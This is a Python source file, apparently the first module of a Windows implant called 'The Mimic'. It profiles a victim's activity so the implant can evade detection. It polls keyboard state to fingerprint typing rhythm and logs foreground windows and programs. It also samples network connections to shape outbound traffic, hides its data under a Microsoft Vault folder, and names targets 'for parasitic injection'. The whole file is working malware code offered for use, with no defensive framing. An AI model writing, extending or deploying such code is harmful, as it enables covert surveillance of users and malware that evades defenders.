"""
The Mimic — Module 1: Behavioral Profiler
Builds a statistical model of the user's normal activity patterns.
Learns: active hours, app usage, typing rhythm, network fingerprint.
The implant uses this model to only operate inside "normal" windows.
"""
import os
import time
import json
import ctypes
import ctypes.wintypes as wt
import struct
import statistics
import collections
import threading
import hashlib
from datetime import datetime, timedelta


# --- Win32 Bindings ---
user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32
psapi = ctypes.windll.psapi

GetForegroundWindow = user32.GetForegroundWindow
GetWindowThreadProcessId = user32.GetWindowThreadProcessId
GetWindowTextW = user32.GetWindowTextW
GetWindowTextLengthW = user32.GetWindowTextLengthW
GetAsyncKeyState = user32.GetAsyncKeyState
GetLastInputInfo = user32.GetLastInputInfo
GetTickCount = kernel32.GetTickCount

OpenProcess = kernel32.OpenProcess
CloseHandle = kernel32.CloseHandle
GetModuleFileNameExW = psapi.GetModuleFileNameExW

PROCESS_QUERY_INFORMATION = 0x0400
PROCESS_VM_READ = 0x0010


class LASTINPUTINFO(ctypes.Structure):
    _fields_ = [("cbSize", ctypes.c_uint), ("dwTime", ctypes.c_uint)]


def get_idle_ms():
    """Milliseconds since last user input."""
    lii = LASTINPUTINFO()
    lii.cbSize = ctypes.sizeof(LASTINPUTINFO)
    GetLastInputInfo(ctypes.byref(lii))
    return GetTickCount() - lii.dwTime


def get_foreground_process():
    """Return (pid, exe_path, window_title) of the foreground window."""
    hwnd = GetForegroundWindow()
    if not hwnd:
        return None, None, None

    pid = ctypes.c_ulong()
    GetWindowThreadProcessId(hwnd, ctypes.byref(pid))

    # Window title
    length = GetWindowTextLengthW(hwnd)
    buf = ctypes.create_unicode_buffer(length + 1)
    GetWindowTextW(hwnd, buf, length + 1)
    title = buf.value

    # Process path
    exe_path = ""
    handle = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, False, pid.value)
    if handle:
        buf = ctypes.create_unicode_buffer(512)
        GetModuleFileNameExW(handle, None, buf, 512)
        exe_path = buf.value
        CloseHandle(handle)

    return pid.value, exe_path, title


class KeystrokeDynamics:
    """
    Captures inter-key timing to build a typing rhythm fingerprint.
    Not logging WHAT is typed — only the timing between presses.
    This fingerprint is used to verify the real user is active.
    """

    def __init__(self, window_size=200):
        self.intervals = collections.deque(maxlen=window_size)
        self._last_press = None
        self._active_keys = set()

    def poll(self):
        """Check all keys, record intervals between presses."""
        now = time.perf_counter()
        for vk in range(0x08, 0xFF):
            state = GetAsyncKeyState(vk)
            pressed = bool(state & 0x8000)
            if pressed and vk not in self._active_keys:
                self._active_keys.add(vk)
                if self._last_press is not None:
                    interval = now - self._last_press
                    if 0.01 < interval < 2.0:  # Filter noise
                        self.intervals.append(interval)
                self._last_press = now
            elif not pressed and vk in self._active_keys:
                self._active_keys.discard(vk)

    @property
    def fingerprint(self):
        """Statistical summary of typing rhythm."""
        if len(self.intervals) < 20:
            return None
        data = list(self.intervals)
        return {
            "mean": statistics.mean(data),
            "median": statistics.median(data),
            "stdev": statistics.stdev(data),
            "p10": sorted(data)[len(data) // 10],
            "p90": sorted(data)[9 * len(data) // 10],
            "count": len(data),
        }


class NetworkBaseline:
    """
    Samples DNS queries and connection counts to build a network activity profile.
    Used to shape outbound comms to match normal patterns.
    """

    def __init__(self):
        self.hourly_connections = collections.defaultdict(list)  # hour -> [count, ...]
        self.dns_interval_samples = []

    def sample(self):
        """Snapshot current network state via netstat parsing."""
        import subprocess
        try:
            result = subprocess.run(
                ["netstat", "-n"], capture_output=True, text=True, timeout=5
            )
            # Count ESTABLISHED connections
            lines = [l for l in result.stdout.splitlines() if "ESTABLISHED" in l]
            hour = datetime.now().hour
            self.hourly_connections[hour].append(len(lines))
        except Exception:
            pass

    @property
    def profile(self):
        """Hourly connection count distribution."""
        out = {}
        for hour, counts in self.hourly_connections.items():
            if counts:
                out[hour] = {
                    "mean": statistics.mean(counts),
                    "stdev": statistics.stdev(counts) if len(counts) > 1 else 0,
                    "samples": len(counts),
                }
        return out


class ActivityProfile:
    """
    Master behavioral profile. Aggregates all sub-profilers.
    After learning period, can answer: "Does this look like normal user behavior right now?"
    """

    LEARN_HOURS = 48  # How long to observe before model is ready
    POLL_INTERVAL = 0.05  # 50ms keystroke poll
    SAMPLE_INTERVAL = 300  # 5min network/app samples

    def __init__(self, profile_path=None):
        self.profile_path = profile_path or os.path.join(
            os.environ.get("APPDATA", "."), "Microsoft", "Vault", "activity.dat"
        )
        self.keystroke = KeystrokeDynamics()
        self.network = NetworkBaseline()

        # Hourly activity tracking
        self.active_hours = collections.defaultdict(int)   # hour -> minutes_active
        self.app_usage = collections.defaultdict(int)       # exe_hash -> seconds
        self.idle_distribution = collections.defaultdict(list)  # hour -> [idle_ms, ...]

        self.start_time = time.time()
        self._running = False

    @property
    def model_ready(self):
        elapsed_hours = (time.time() - self.start_time) / 3600
        return elapsed_hours >= self.LEARN_HOURS

    def is_normal_window(self):
        """Is the current moment consistent with learned user behavior?"""
        if not self.model_ready:
            return False  # Don't act during learning phase

        hour = datetime.now().hour
        idle = get_idle_ms()

        # Check 1: Is this hour normally active?
        if self.active_hours.get(hour, 0) < 5:
            return False  # User is rarely active at this hour

        # Check 2: Is user currently present? (idle < 5 min)
        if idle > 300_000:
            return False

        # Check 3: Is idle pattern consistent with this hour?
        hour_idles = self.idle_distribution.get(hour, [])
        if len(hour_idles) >= 2 and idle > statistics.mean(hour_idles) + 2 * statistics.stdev(hour_idles):
            return False  # Unusually idle for this hour

        return True

    def get_active_process(self):
        """Return current foreground process info for parasitic injection."""
        return get_foreground_process()

    def _profile_loop(self):
        """Main profiling loop. Runs in background thread."""
        last_sample = 0
        while self._running:
            # Keystroke timing (fast poll)
            self.keystroke.poll()

            # Periodic sampling (slow)
            now = time.time()
            if now - last_sample >= self.SAMPLE_INTERVAL:
                last_sample = now
                hour = datetime.now().hour

                # Record activity
                idle = get_idle_ms()
                if idle < 60_000:  # Active in last minute
                    self.active_hours[hour] += 5  # 5 minutes per sample

                self.idle_distribution[hour].append(idle)

                # App usage
                pid, exe, title = get_foreground_process()
                if exe:
                    exe_hash = hashlib.md5(exe.lower().encode()).hexdigest()[:8]
                    self.app_usage[exe_hash] += self.SAMPLE_INTERVAL

                # Network baseline
                self.network.sample()

                # Persist periodically
                self._save()

            time.sleep(self.POLL_INTERVAL)

    def start(self):
        """Start background profiling."""
        self._running = True
        t = threading.Thread(target=self._profile_loop, daemon=True)
        t.start()

    def stop(self):
        self._running = False

    def _save(self):
        """Persist profile to disk."""
        data = {
            "start_time": self.start_time,
            "active_hours": dict(self.active_hours),
            "app_usage": dict(self.app_usage),
            "idle_distribution": {
                str(k): v[-50:] for k, v in self.idle_distribution.items()
            },
            "keystroke_fingerprint": self.keystroke.fingerprint,
            "network_profile": self.network.profile,
        }
        os.makedirs(os.path.dirname(self.profile_path), exist_ok=True)
        with open(self.profile_path, "w") as f:
            json.dump(data, f)

    def load(self):
        """Load existing profile from disk."""
        try:
            with open(self.profile_path) as f:
                data = json.load(f)
            self.start_time = data.get("start_time", self.start_time)
            self.active_hours.update(data.get("active_hours", {}))
            self.app_usage.update(data.get("app_usage", {}))
            for k, v in data.get("idle_distribution", {}).items():
                self.idle_distribution[int(k)] = v
            return True
        except (FileNotFoundError, json.JSONDecodeError):
            return False


if __name__ == "__main__":
    # Demo: profile for 60 seconds and dump stats
    profile = ActivityProfile()
    profile.load()
    profile.LEARN_HOURS = 0  # Instant for demo
    profile.start()
    print("[Mimic Profiler] Learning user behavior...")
    try:
        while True:
            time.sleep(10)
            pid, exe, title = get_foreground_process()
            idle = get_idle_ms()
            fp = profile.keystroke.fingerprint
            print(f"  FG: {os.path.basename(exe or '?'):30s} | Idle: {idle:>6d}ms | "
                  f"Normal window: {profile.is_normal_window()} | "
                  f"Typing rhythm: {fp['mean']:.3f}s avg" if fp else "  (collecting keystrokes...)")
    except KeyboardInterrupt:
        profile.stop()
        print("\n[Profiler stopped]")
